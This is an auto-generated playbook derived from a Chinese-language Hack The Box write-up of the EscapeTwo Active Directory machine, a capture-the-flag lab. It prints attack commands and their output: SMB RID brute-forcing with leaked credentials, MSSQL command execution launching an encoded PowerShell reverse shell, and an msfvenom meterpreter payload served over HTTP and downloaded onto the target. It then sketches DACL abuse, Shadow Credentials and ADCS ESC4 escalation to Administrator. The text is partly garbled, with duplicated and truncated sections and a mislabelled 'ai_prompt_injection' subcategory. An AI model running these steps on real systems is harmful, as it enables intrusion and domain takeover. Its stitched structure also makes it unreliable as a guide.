# EscapeTwo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F5B23F1EDB9C63ED`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/unclasified/EscapeTwo/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/EscapeTwo/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** CTF 11
**Difficulty:** easy

## Description

在扫描结果中得到两个主机名，将其添加到 /etc/hosts DC01.sequel.htb sequel.htb

## Concept

在扫描结果中得到两个主机名，将其添加到 /etc/hosts DC01.sequel.htb sequel.htb

## Objective

Reproduce the documented solution for EscapeTwo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 信息搜集
- Windows SMB 探测
- Windows SMB 探测 (command 2)
- Windows SMB 探测 (command 3)

## Tools

nmap, netcat, python, file, smbclient, crackmapexec, impacket, bloodhound, evil-winrm

## Phases

### analysis: 信息搜集

在扫描结果中得到两个主机名，将其添加到 /etc/hosts DC01.sequel.htb sequel.htb

**Expected:** ┌──(randark ㉿ kali)-[~]
└─$ sudo ./tools/fscan-1.8.4/fscan -h {target_ip}
start infoscan
{target_ip}:135 open
{target_ip}:445 open
{target_ip}:139 open
{target_ip}:1433 open
{target_ip}:88 open
[*] alive ports len is: 5
start vulscan
[*] NetInfo
[*]{target_ip}
   [->]DC01
   [->]{target_ip}
已完成 5/5
[*] 扫描结束, 耗时: 58.843735496s

┌──(randark ㉿ kali)-[~]
└─$ sudo nmap -v --min-rate=2000 -A -p- {target_ip}
Nmap scan report for bogon ({target_ip})
Host is up (0.11s latency).
Not shown: 65509 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-04-03 00:46:14Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: sequel.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-04-03T00:47:55+00:00; -18m55s from scanner tim

### analysis: Windows SMB 探测

尝试列出共享目录 看一下 Accounting Department 这个共享有什么东西 将两个 xlsx 表格文件下载下来查看 但是出于未知原因，下载得到的 xlsx 文件存在有数据块错误 手动进行修复之后，在 accounts.xlsx 文件中得到以下凭据

```bash
┌──(randark ㉿ kali)-[~]
└─$ crackmapexec smb sequel.htb -u "rose" -p "KxEPkKe6R8su" --rid-brute
SMB         sequel.htb      445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:sequel.htb) (signing:True) (SMBv1:False)
SMB         sequel.htb      445    DC01             [+] sequel.htb\rose:KxEPkKe6R8su
SMB         sequel.htb      445    DC01             [+] Brute forcing RIDs
SMB         sequel.htb      445    DC01             498: SEQUEL\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         sequel.htb      445    DC01             500: SEQUEL\Administrator (SidTypeUser)
SMB         sequel.htb      445    DC01             501: SEQUEL\Guest (SidTypeUser)
SMB         sequel.htb      445    DC01             502: SEQUEL\krbtgt (SidTypeUser)
SMB         sequel.htb      445    DC01             512: SEQUEL\Domain Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             513: SEQUEL\Domain Users (SidTypeGroup)
SMB         sequel.htb      445    DC01             514: SEQUEL\Domain Guests (SidTypeGroup)
SMB         sequel.htb      445    DC01             515: SEQUEL\Domain Computers (SidTypeGroup)
SMB         sequel.htb      445    DC01             516: SEQUEL\Domain Controllers (SidTypeGroup)
SMB         sequel.htb      445    DC01             517: SEQUEL\Cert Publishers (SidTypeAlias)
SMB         sequel.htb      445    DC01             518: SEQUEL\Schema Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             519: SEQUEL\Enterprise Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             520: SEQUEL\Group Policy Creator Owners (SidTypeGroup)
SMB         sequel.htb      445    DC01             521: SEQUEL\Read-only Domain Controllers (SidTypeGroup)
SMB         sequel.htb      445    DC01             522: SEQUEL\Cloneable Domain Controllers (SidTypeGroup)
SMB         sequel.htb      445    DC01             525: SEQUEL\Protected Users (SidTypeGroup)
SMB         sequel.htb      445    DC01             526: SEQUEL\Key Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             527: SEQUEL\Enterprise Key Admins (SidTypeGroup)
SMB         sequel.htb      445    DC01             553: SEQUEL\RAS and IAS Servers (SidTypeAlias)
SMB         sequel.htb      445    DC01             571: SEQUEL\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         sequel.htb      445    DC01             572: SEQUEL\Denied RODC Password Replication Group (SidTypeAlias)
SMB         sequel.htb      445    DC01             1000: SEQUEL\DC01$ (SidTypeUser)
SMB         sequel.htb      445    DC01             1101: SEQUEL\DnsAdmins (SidTypeAlias)
SMB         sequel.htb      445    DC01             1102: SEQUEL\DnsUpdateProxy (SidTypeGroup)
SMB         sequel.htb      445    DC01             1103: SEQUEL\michael (SidTypeUser)
SMB         sequel.htb      445    DC01             1114: SEQUEL\ryan (SidTypeUser)
SMB         sequel.htb      445    DC01             1116: SEQUE
```

### analysis: Windows SMB 探测 (command 2)

尝试列出共享目录 看一下 Accounting Department 这个共享有什么东西 将两个 xlsx 表格文件下载下来查看 但是出于未知原因，下载得到的 xlsx 文件存在有数据块错误 手动进行修复之后，在 accounts.xlsx 文件中得到以下凭据

```bash
┌──(randark ㉿ kali)-[~]
└─$ smbclient -U rose -L {target_ip}
Password for [WORKGROUP\rose]:

        Sharename               Type      Comment
        ---------               ----      -------
        Accounting Department   Disk
        ADMIN$                  Disk      Remote Admin
        C$                      Disk      Default share
        IPC$                    IPC       Remote IPC
        NETLOGON                Disk      Logon server share
        SYSVOL                  Disk      Logon server share
        Users                   Disk
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to {target_ip} failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

### analysis: Windows SMB 探测 (command 3)

尝试列出共享目录 看一下 Accounting Department 这个共享有什么东西 将两个 xlsx 表格文件下载下来查看 但是出于未知原因，下载得到的 xlsx 文件存在有数据块错误 手动进行修复之后，在 accounts.xlsx 文件中得到以下凭据

```bash
┌──(randark ㉿ kali)-[~]
└─$ smbclient //{target_ip}/'Accounting Department' -U rose
Password for [WORKGROUP\rose]:
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Sun Jun  9 18:52:21 2024
  ..                                  D        0  Sun Jun  9 18:52:21 2024
  accounting_2024.xlsx                A    10217  Sun Jun  9 18:14:49 2024
  accounts.xlsx                       A     6780  Sun Jun  9 18:52:07 2024

                6367231 blocks of size 4096. 928869 blocks available
```

### analysis: Windows Mssql

结合扫描到的 mssql 服务，以及泄露的 sa@sequel.htb 凭据，尝试登录 mssql 服务 尝试基于 mssql 服务反弹 shell

```bash
# Session 1
┌──(randark ㉿ kali)-[~]
└─$ netexec mssql sequel.htb -u sa -p MSSQLP@ssw0rd! --local-auth -x 'powershell -e J.........pAA=='
MSSQL       {target_ip}     1433   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:sequel.htb)
MSSQL       {target_ip}     1433   DC01             [+] DC01\sa:MSSQLP@ssw0rd! (Pwn3d!)
MSSQL       {target_ip}     1433   DC01             [-] Execute command failed, error: 'NXCAdapter' object has no attribute 'merge_extra'

# Session 2
┌──(randark ㉿ kali)-[~]
└─$ nc -lvnp 9999
listening on [any] 9999 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 50242
whoami
sequel\sql_svc
PS C:\Windows\system32>
```

**Expected:** ┌──(randark ㉿ kali)-[~]
└─$ netexec mssql sequel.htb -u sa -p MSSQLP@ssw0rd!
[*] First time use detected
[*] Creating home directory structure
[*] Creating missing folder logs
[*] Creating missing folder modules
[*] Creating missing folder protocols
[*] Creating missing folder workspaces
[*] Creating missing folder obfuscated_scripts
[*] Creating missing folder screenshots
[*] Creating default workspace
[*] Initializing WINRM protocol database
[*] Initializing SMB protocol database
[*] Initializing LDAP protocol database
[*] Initializing SSH protocol database
[*] Initializing RDP protocol database
[*] Initializing WMI protocol database
[*] Initializing MSSQL protocol database
[*] Initializing NFS protocol database
[*] Initializing VNC protocol database
[*] Initializing FTP protocol database
[*] Copying default configuration file
MSSQL       {target_ip}     1433   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:sequel.htb)
MSSQL       {target_ip}     1433

### analysis: 权限维持 sequel\sql_svc

部署载荷之后，建立监听接收 C2 会话

**Expected:** # Kali
┌──(randark ㉿ kali)-[~]
└─$ msfvenom -p windows/meterpreter/reverse_tcp LHOST={target_ip} LPORT=9111 -f exe -o {target_ip}-9111.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 354 bytes
Final size of exe file: 73802 bytes
Saved as: {target_ip}-9111.exe
┌──(randark ㉿ kali)-[~]
└─$ sudo python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
{target_ip} - - [03/Apr/2025 09:58:00] "GET /{target_ip}-9111.exe HTTP/1.1" 200 -

# Machine
PS C:\Windows\system32> Invoke-WebRequest -Uri {target_ip}/{target_ip}-9111.exe -OutFile C:\\Users\\Public\\Downloads\\exp.exe
PS C:\Windows\system32> ls C:\\Users\\Public\\Downloads

    Directory: C:\Users\Public\Downloads

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----         4/2/2025   6:43 PM 
...
msf6 > use exploit/multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/re

### analysis: 提权至 ryan

以 SEQUEL\sql_svc 用户的权限，在靶机上搜集信息，得到 [OPTIONS] ACTION="Install" QUIET="True" FEATURES=SQL INSTANCENAME="SQLEXPRESS" INSTANCEID="SQLEXPRESS" RSSVCACCOUNT="NT Service\ReportServer$SQLEXPRESS" AGTSVCACCOUNT="NT AUTHORITY\NETWORK SERVICE" AGTSVCSTARTUPTYPE="Manual" COMMFABRICPORT="0" COMMFABRICNETWORKLEVEL=""0" COMMFABRICENCRYPTION="0" MATRIXCMBRICKCOMMPORT="0" SQLSVCSTARTUPTYPE="Automatic" FILESTREAMLEVEL="0" ENABLERANU="False" SQLCOLLATION="SQL_Latin1_General_CP1_CI_AS" SQLSVCACCOUNT="SEQUEL\sql_svc

Documented artifact:
然后启动 `bloodhound` 进行分析

参考 [Active Directory - Access Controls ACL/ACE - Internal All The Things](https://swisskyrepo.github.io/InternalAllTheThings/active-directory/ad-adds-acl-ace/#writedacl)

先将 ryan 设置成 owner

**Expected:** 尝试使用 `ryan:WqSZAF6CysDQbGb3` 这个凭据，通过 `evil-winrm` 进行攻击
...
## 权限维持 sequel\ryan
...
## FLAG - USER
...
## BloodHound 枚举
...
参考 [DACL (Discretionary Access Control List) Attack | Exploit Notes](https://exploit-notes.hdks.org/exploit/windows/active-directory/dacl-attack/#2.-read-dacl)

而后利用 dacledit 修改 ACL
...
即可尝试获取 Shadow Credentials
...
将票据保存至环境变量
...
而后尝试枚举漏洞
...
## Windows 域攻击

参考 ESC4 - Access Control Vulnerabilities [Active Directory - Certificate Services - Internal All The Things](https://swisskyrepo.github.io/InternalAllTheThings/active-directory/ad-adcs-certificate-services/#esc4-access-control-vulnerabilities)
...
得到 `administrator_10.pfx` 之后，使用证书获取 `Administrator` 的哈希
...
即可获取到 `Administrator` 用户的 shell
...
## FLAG - ROOT

### analysis: 提权至 ryan (command 2)

以 SEQUEL\sql_svc 用户的权限，在靶机上搜集信息，得到 [OPTIONS] ACTION="Install" QUIET="True" FEATURES=SQL INSTANCENAME="SQLEXPRESS" INSTANCEID="SQLEXPRESS" RSSVCACCOUNT="NT Service\ReportServer$SQLEXPRESS" AGTSVCACCOUNT="NT AUTHORITY\NETWORK SERVICE" AGTSVCSTARTUPTYPE="Manual" COMMFABRICPORT="0" COMMFABRICNETWORKLEVEL=""0" COMMFABRICENCRYPTION="0" MATRIXCMBRICKCOMMPORT="0" SQLSVCSTARTUPTYPE="Automatic" FILESTREAMLEVEL="0" ENABLERANU="False" SQLCOLLATION="SQL_Latin1_General_CP1_CI_AS" SQLSVCACCOUNT="SEQUEL\sql_svc

**Expected:** 尝试使用 `ryan:WqSZAF6CysDQbGb3` 这个凭据，通过 `evil-winrm` 进行攻击
...
## 权限维持 sequel\ryan
...
## FLAG - USER
...
## BloodHound 枚举
...
参考 [DACL (Discretionary Access Control List) Attack | Exploit Notes](https://exploit-notes.hdks.org/exploit/windows/active-directory/dacl-attack/#2.-read-dacl)

而后利用 dacledit 修改 ACL
...
即可尝试获取 Shadow Credentials
...
将票据保存至环境变量
...
而后尝试枚举漏洞
...
## Windows 域攻击

参考 ESC4 - Access Control Vulnerabilities [Active Directory - Certificate Services - Internal All The Things](https://swisskyrepo.github.io/InternalAllTheThings/active-directory/ad-adcs-certificate-services/#esc4-access-control-vulnerabilities)
...
得到 `administrator_10.pfx` 之后，使用证书获取 `Administrator` 的哈希
...
即可获取到 `Administrator` 用户的 shell
...
## FLAG - ROOT

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/unclasified/EscapeTwo/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/unclasified/EscapeTwo/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
